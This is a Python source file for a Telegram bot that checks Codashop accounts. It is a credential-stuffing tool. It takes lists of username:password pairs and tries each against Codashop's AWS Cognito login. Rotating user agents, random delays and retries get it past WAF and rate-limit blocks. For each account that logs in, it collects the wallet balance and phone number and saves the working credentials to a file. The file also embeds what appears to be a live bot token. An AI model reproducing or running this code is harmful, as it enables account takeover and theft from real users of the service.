import os
import sys
import requests
import json
import random
from concurrent.futures import ThreadPoolExecutor, as_completed
from colorama import init, Fore, Back, Style
from collections import defaultdict
import time
import threading
from datetime import datetime
import telebot
from telebot import types

# Initialize colorama
init(autoreset=True)

# Create results directory if it doesn't exist
results_dir = "/storage/emulated/0/results"
os.makedirs(results_dir, exist_ok=True)

# Telegram Bot Token (Replace with your actual bot token)
BOT_TOKEN = "8060799474:AAHMSRmnhDa1lxapKxrLxwufEsUuUi7_Av0"
bot = telebot.TeleBot(BOT_TOKEN)

# Country code mapping
country_map = {
    '608': 'Philippines (PH)',
    '360': 'Indonesia (ID)',
    '702': 'Singapore (SG)',
    '458': 'Malaysia (MY)',
    '764': 'Thailand (TH)',
    '704': 'Vietnam (VN)',
    '116': 'Cambodia (KH)',
    '418': 'Laos (LA)',
    '104': 'Myanmar (MM)',
    '096': 'Brunei (BN)', 
    '410': 'South Korea (KR)', 
    '792': 'Sweden (SE)', 
    '826': 'United Kingdom (GB)', 
    '986': 'Brazil (BR)' 
}

def format_date(timestamp):
    if timestamp == 'N/A':
        return timestamp
    try:
        return datetime.fromtimestamp(timestamp/1000).strftime('%Y-%m-%d %H:%M:%S')
    except:
        return 'N/A'

class StatusCounter:
    def __init__(self, total):
        self.total = total
        self.hits = 0
        self.fails = 0
        self.waf_blocks = 0
        self.lock = threading.Lock()
        
    def add_hit(self):
        with self.lock:
            self.hits += 1
            
    def add_fail(self):
        with self.lock:
            self.fails += 1
            
    def add_waf(self):
        with self.lock:
            self.waf_blocks += 1
            
    def get_status(self):
        with self.lock:
            processed = self.hits + self.fails
            return (f"Process: {processed}/{self.total} | Hits: {self.hits} | Fails: {self.fails}")

status_counter = None

def get_random_ua():
    user_agents = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (Linux; Android 10; SM-A505FN) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.120 Mobile Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Safari/605.1.15"
    ]
    return random.choice(user_agents)

def save_hit(account, wallet_info=None):
    if wallet_info:
        with open(f"{results_dir}/coda_hits.txt", "a", encoding='utf-8') as hit_file:
            hit_file.write(
                f"{account} | Balance = {wallet_info.get('balanceAmount', 0)} | "
                f"CountryCode = {wallet_info.get('currencyCode', 'N/A')} | "
                f"Mobile = {wallet_info.get('mobile', 'N/A')} | "
                f"TotalSpent = {wallet_info.get('totalSpent', 0)}\n"
            )

def get_wallet_info(id_token):
    wallet_url = "https://wallet-api.codacash.com/user/wallet"
    wallet_headers = {
        "Authorization": f"Bearer {id_token}",
        "x-country-code": "608",
        "User-Agent": get_random_ua(),
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "en-US,en;q=0.9",
        "Content-Type": "application/json",
        "Origin": "https://www.codashop.com",
        "Referer": "https://www.codashop.com/",
        "Sec-Fetch-Dest": "empty",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Site": "cross-site"
    }
    
    try:
        time.sleep(random.uniform(1, 2))
        response = requests.get(wallet_url, headers=wallet_headers, timeout=30)
        
        if response.status_code == 200:
            wallet_data = response.json()
            # Different API might return data directly or in different structure
            if 'data' in wallet_data:
                return wallet_data.get('data', {})
            elif 'balanceAmount' in wallet_data:
                return wallet_data
            else:
                # Try to extract any available info
                return {
                    'balanceAmount': wallet_data.get('balanceAmount', 0),
                    'currencyCode': wallet_data.get('currencyCode', '608'),
                    'mobile': wallet_data.get('mobile', 'N/A'),
                    'totalSpent': wallet_data.get('totalSpent', 0)
                }
        
        # If main endpoint fails, try alternative endpoints
        if response.status_code != 200:
            return get_wallet_info_alternative(id_token)
            
    except Exception as e:
        print(f"Wallet info error: {e}")
        return None
    
    return None

def get_wallet_info_alternative(id_token):
    """Alternative method to get wallet info"""
    alternative_urls = [
        "https://wallet-api.codacash.com/api/v1/wallet",
        "https://api.codashop.com/user/wallet",
        "https://api.codashop.com/api/user/wallet"
    ]
    
    for url in alternative_urls:
        try:
            wallet_headers = {
                "Authorization": f"Bearer {id_token}",
                "x-country-code": "608",
                "User-Agent": get_random_ua(),
                "Accept": "application/json",
                "Accept-Language": "en-US,en;q=0.9"
            }
            
            time.sleep(1)
            response = requests.get(url, headers=wallet_headers, timeout=20)
            
            if response.status_code == 200:
                wallet_data = response.json()
                if 'data' in wallet_data:
                    return wallet_data.get('data', {})
                elif 'balanceAmount' in wallet_data:
                    return wallet_data
                    
        except:
            continue
    
    return None

def get_user_profile(id_token):
    """Get user profile information as fallback"""
    profile_url = "https://cognito-idp.ap-southeast-1.amazonaws.com/"
    profile_headers = {
        "Authorization": id_token,
        "User-Agent": get_random_ua(),
        "Accept": "application/json",
        "Content-Type": "application/x-amz-json-1.1",
        "X-Amz-Target": "AWSCognitoIdentityProviderService.GetUser"
    }
    
    try:
        response = requests.post(profile_url, headers=profile_headers, data="{}", timeout=20)
        if response.status_code == 200:
            return response.json()
    except:
        pass
    
    return None

def check_account(account, max_retries=3):
    time.sleep(random.uniform(1, 3))
    
    try:
        username, password = account.split(':', 1)
    except ValueError:
        status_counter.add_fail()
        return f"[FAIL] {account} | Invalid format (expected user:pass)"
    
    auth_url = "https://cognito-idp.ap-southeast-1.amazonaws.com/"
    auth_headers = {
        "Host": "cognito-idp.ap-southeast-1.amazonaws.com",
        "User-Agent": get_random_ua(),
        "X-Amz-Target": "AWSCognitoIdentityProviderService.InitiateAuth",
        "Content-Type": "application/x-amz-json-1.1",
        "Origin": "https://www.codashop.com",
        "Referer": "https://www.codashop.com/",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept": "*/*"
    }
    
    auth_data = {
        "AuthFlow": "USER_PASSWORD_AUTH",
        "ClientId": "437f3u0sfh7h0av5rlrrjdtmsb",
        "AuthParameters": {
            "USERNAME": username,
            "PASSWORD": password
        },
        "ClientMetadata": {
            "country_code": "ph",
            "country_name": "Philippines",
            "lang_code": "en"
        }
    }

    for attempt in range(max_retries):
        try:
            time.sleep(random.uniform(0.5, 2.5))
            auth_response = requests.post(auth_url, headers=auth_headers, data=json.dumps(auth_data), timeout=20)
            
            # Enhanced WAF detection with better handling
            if auth_response.status_code in [403, 503]:
                if any(keyword.lower() in auth_response.text.lower() for keyword in 
                      ["waf", "security", "blocked", "forbidden", "captcha"]):
                    status_counter.add_waf()
                    time.sleep(random.uniform(5, 15))  # Longer delay for WAF
                    if attempt < max_retries - 1:
                        continue
                    return f"[WAF] {username}:{password} | WAF Block (Attempt {attempt + 1})"
            
            if auth_response.status_code == 429:
                time.sleep((attempt + 1) * 5)
                if attempt < max_retries - 1:
                    continue
                status_counter.add_fail()
                return f"[FAIL] {username}:{password} | Rate Limited"
            
            if auth_response.status_code >= 500:
                if attempt < max_retries - 1:
                    continue
                status_counter.add_fail()
                return f"[FAIL] {username}:{password} | Server Error"
            
            auth_result = auth_response.json()
            
            if "UserNotFoundException" in str(auth_result):
                status_counter.add_fail()
                return f"[FAIL] {username}:{password} | Account doesn't exist"
            
            if "NotAuthorizedException" in str(auth_result):
                status_counter.add_fail()
                return f"[FAIL] {username}:{password} | Incorrect password"
            
            id_token = auth_result.get("AuthenticationResult", {}).get("IdToken", "")
            
            if not id_token:
                status_counter.add_hit()
                return f"[HIT] {username}:{password} | Login success (no token) | ph"
            
            wallet_info = get_wallet_info(id_token)
            
            status_counter.add_hit()
            if wallet_info:
                save_hit(f"{username}:{password}", wallet_info)
                country_code = wallet_info.get('currencyCode', '608')
                balance = wallet_info.get('balanceAmount', 0)
                country_name = country_map.get(country_code, f"Unknown ({country_code})")
                return f"[HIT] {username}:{password} | Login success | Balance: {balance} | Country: {country_name} | ph"
            else:
                # Even if no wallet info, account is still valid
                save_hit(f"{username}:{password}")
                return f"[HIT] {username}:{password} | Login success | No Wallet Found | ph"
            
        except requests.exceptions.SSLError:
            if attempt < max_retries - 1:
                continue
            status_counter.add_fail()
            return f"[FAIL] {username}:{password} | SSL Error"
        except requests.exceptions.ConnectionError:
            if attempt < max_retries - 1:
                continue
            status_counter.add_fail()
            return f"[FAIL] {username}:{password} | Connection Error"
        except requests.Timeout:
            if attempt < max_retries - 1:
                continue
            status_counter.add_fail()
            return f"[FAIL] {username}:{password} | Timeout"
        except Exception as e:
            if attempt < max_retries - 1:
                continue
            status_counter.add_fail()
            return f"[FAIL] {username}:{password} | Error: {str(e)}"
    
    status_counter.add_fail()
    return f"[FAIL] {username}:{password} | Max retries exceeded"

def check_single_account(account):
    """Check a single account and return formatted result"""
    try:
        username, password = account.split(':', 1)
    except ValueError:
        return f"❌ Invalid format (expected user:pass)"
    
    auth_url = "https://cognito-idp.ap-southeast-1.amazonaws.com/"
    auth_headers = {
        "Host": "cognito-idp.ap-southeast-1.amazonaws.com",
        "User-Agent": get_random_ua(),
        "X-Amz-Target": "AWSCognitoIdentityProviderService.InitiateAuth",
        "Content-Type": "application/x-amz-json-1.1",
        "Origin": "https://www.codashop.com",
        "Referer": "https://www.codashop.com/",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept": "*/*"
    }
    
    auth_data = {
        "AuthFlow": "USER_PASSWORD_AUTH",
        "ClientId": "437f3u0sfh7h0av5rlrrjdtmsb",
        "AuthParameters": {
            "USERNAME": username,
            "PASSWORD": password
        },
        "ClientMetadata": {
            "country_code": "ph",
            "country_name": "Philippines",
            "lang_code": "en"
        }
    }

    try:
        auth_response = requests.post(auth_url, headers=auth_headers, data=json.dumps(auth_data), timeout=20)
        
        if auth_response.status_code in [403, 429, 503]:
            return f"🛡️ WAF Blocked - Try again later"
        
        auth_result = auth_response.json()
        
        if "UserNotFoundException" in str(auth_result):
            return f"❌ Account doesn't exist"
        
        if "NotAuthorizedException" in str(auth_result):
            return f"❌ Incorrect password"
        
        id_token = auth_result.get("AuthenticationResult", {}).get("IdToken", "")
        
        if not id_token:
            return f"✅ **VALID**\n👤 Account: `{username}`\n💰 Balance: `0`\n🌍 Country: `Philippines`\n⚠️ Limited account info"
        
        # Try to get wallet info with multiple methods
        wallet_info = get_wallet_info(id_token)
        
        if wallet_info:
            country_code = wallet_info.get('currencyCode', '608')
            balance = wallet_info.get('balanceAmount', 0)
            country_name = country_map.get(country_code, 'Philippines')
            mobile = wallet_info.get('mobile', 'N/A')
            
            return f"✅ **VALID**\n👤 Account: `{username}`\n💰 Balance: `{balance}`\n🌍 Country: `{country_name}`\n📱 Mobile: `{mobile}`"
        else:
            # Even without wallet info, account is valid
            return f"✅ **VALID**\n👤 Account: `{username}`\n💰 Balance: `0`\n🌍 Country: `Philippines`\n💡 Basic account (no wallet)"
            
    except Exception as e:
        return f"❌ Error: {str(e)}"

# Telegram Bot Handlers
@bot.message_handler(commands=['start', 'help'])
def send_welcome(message):
    welcome_text = """
🤖 **Codashop Account Checker Bot**

Send me accounts in format:
`username:password`

Or use /check command followed by account:
`/check username:password`

I'll check if the Codashop account is valid and show you the balance and country information!
    """
    bot.reply_to(message, welcome_text, parse_mode='Markdown')

@bot.message_handler(commands=['check'])
def check_single_command(message):
    try:
        account = message.text.split('/check ')[1].strip()
        if ':' not in account:
            bot.reply_to(message, "❌ Invalid format! Use: `/check username:password`", parse_mode='Markdown')
            return
        
        bot.reply_to(message, "🔍 Checking Codashop account...")
        result = check_single_account(account)
        bot.reply_to(message, result, parse_mode='Markdown')
        
    except IndexError:
        bot.reply_to(message, "❌ Please provide an account! Use: `/check username:password`", parse_mode='Markdown')
    except Exception as e:
        bot.reply_to(message, f"❌ Error: {str(e)}")

@bot.message_handler(func=lambda message: ':' in message.text and not message.text.startswith('/'))
def check_account_message(message):
    account = message.text.strip()
    bot.reply_to(message, "🔍 Checking Codashop account...")
    result = check_single_account(account)
    bot.reply_to(message, result, parse_mode='Markdown')

@bot.message_handler(commands=['bulk'])
def bulk_check_command(message):
    bot.reply_to(message, "📁 Please send me a text file containing accounts (one per line in format username:password)")

@bot.message_handler(content_types=['document'])
def handle_document(message):
    try:
        file_info = bot.get_file(message.document.file_id)
        downloaded_file = bot.download_file(file_info.file_path)
        
        with open("temp_accounts.txt", "wb") as f:
            f.write(downloaded_file)
        
        bot.reply_to(message, "📥 File received! Processing accounts...")
        
        with open("temp_accounts.txt", "r", encoding='utf-8', errors='ignore') as f:
            accounts = [line.strip() for line in f if line.strip() and ':' in line]
        
        if not accounts:
            bot.reply_to(message, "❌ No valid accounts found in the file!")
            return
        
        global status_counter
        status_counter = StatusCounter(len(accounts))
        
        bot.reply_to(message, f"🔍 Processing {len(accounts)} accounts... This may take a while.")
        
        results = []
        valid_count = 0
        
        for account in accounts:
            result = check_single_account(account)
            results.append(f"`{account}` - {result}")
            if "✅" in result:
                valid_count += 1
        
        # Send summary
        summary = f"📊 **Check Complete!**\n✅ Valid: {valid_count}\n❌ Invalid: {len(accounts) - valid_count}\n📝 Total: {len(accounts)}"
        bot.reply_to(message, summary, parse_mode='Markdown')
        
        # Send results in chunks (Telegram has message length limits)
        result_text = "\n".join(results)
        if len(result_text) > 4000:
            chunks = [result_text[i:i+4000] for i in range(0, len(result_text), 4000)]
            for chunk in chunks:
                bot.reply_to(message, f"```\n{chunk}\n```", parse_mode='Markdown')
                time.sleep(1)
        else:
            bot.reply_to(message, f"```\n{result_text}\n```", parse_mode='Markdown')
        
        # Clean up
        if os.path.exists("temp_accounts.txt"):
            os.remove("temp_accounts.txt")
            
    except Exception as e:
        bot.reply_to(message, f"❌ Error processing file: {str(e)}")

def main():
    print(f"""{Fore.CYAN}
    ╔═════════════════════════════════════════════════════════════════╗
    ║       ____ _            _             ____          _           ║
    ║      / ___| | __ _ _ __| | __        / ___|___   __| | __ _     ║
    ║     | |   | |/ _` | '__| |/ /       | |   / _ \ / _` |/ _` |    ║
    ║     | |___| | (_| | |  |   <        | |__| (_) | (_| | (_| |    ║
    ║      \____|_|\__,_|_|  |_|\_\        \____\___/ \__,_|\__,_|    ║
    ║                                                                 ║
    ╚═════════════════════════════════════════════════════════════════╝
    {Style.RESET_ALL}""")
    
    print(f"\033[1m           {Back.BLUE}{Style.RESET_ALL}{Fore.WHITE}{Back.RED}{Style.RESET_ALL}{Fore.WHITE}{Back.RED} Codashop Checker Telegram Bot {Back.BLUE}{Back.BLUE}{Back.BLUE}\033[0m")
    print(f"\n{Fore.GREEN}🤖 Telegram Bot Started!")
    print(f"{Fore.YELLOW}📱 Send /start to begin checking accounts")
    
    try:
        bot.polling(none_stop=True)
    except Exception as e:
        print(f"{Fore.RED}Bot error: {e}")
        print(f"{Fore.YELLOW}Restarting bot...")
        time.sleep(5)
        main()

if __name__ == "__main__":
    main()